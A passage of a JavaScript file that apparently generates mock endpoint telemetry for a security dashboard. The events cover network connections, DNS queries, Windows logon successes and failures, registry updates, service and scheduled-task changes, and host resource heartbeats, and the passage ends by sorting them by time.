        payload = { DstIp: pick(fillRng, ['10.10.10.5', '10.10.10.8', '10.10.30.20', '52.96.12.44']), DstPort: pick(fillRng, [443, 80, 445, 3389]), Protocol: 'TCP' }
        break
      case 'dns.query': {
        const q = pick(fillRng, dns)
        summary = `A ${q}`
        payload = { Query: q, Type: pick(fillRng, ['A', 'AAAA', 'TXT']) }
        break
      }
      case 'auth.logon':
        summary = `4624 logon ${u}`
        payload = { TargetUserName: u, LogonType: pick(fillRng, [2, 3, 10]) }
        break
      case 'auth.logon_fail':
        summary = `4625 failed logon ${u}`
        payload = { TargetUserName: u, Status: '0xC000006A' }
        break
      case 'registry.set':
        summary = 'registry value updated'
        payload = { TargetObject: 'HKLM\\SOFTWARE\\Company\\Agent\\Config', ValueType: 'REG_DWORD', Details: intRange(fillRng, 0, 40) }
        break
      case 'service.install':
        summary = 'service state changed'
        payload = { ServiceName: pick(fillRng, ['W32Time', 'Dhcp', 'CompanyAgent', 'SysMon']), State: pick(fillRng, ['Running', 'Stopped']) }
        break
      case 'task.change':
        summary = `task ${pick(fillRng, ['created', 'updated', 'deleted'])}`
        payload = { TaskName: `\\Custom\\${pick(fillRng, ['NightlyIndex', 'BackupCheck', 'LogRotate'])}`, User: `CORP\\${u}` }
        break
      case 'host.metrics':
        summary = `heartbeat: cpu ${intRange(fillRng, 5, 70)}%`
        payload = { Cpu: intRange(fillRng, 5, 70), Mem: intRange(fillRng, 20, 90), Disk: intRange(fillRng, 10, 90) }
        break
    }
    seedEvents.push({ id: `EVT-${num}`, type, endpointId: ep, ts: NOW - minAgo * MIN, summary, payload, sim: false })
  }
}

seedEvents.sort((a, b) => b.ts - a.ts)
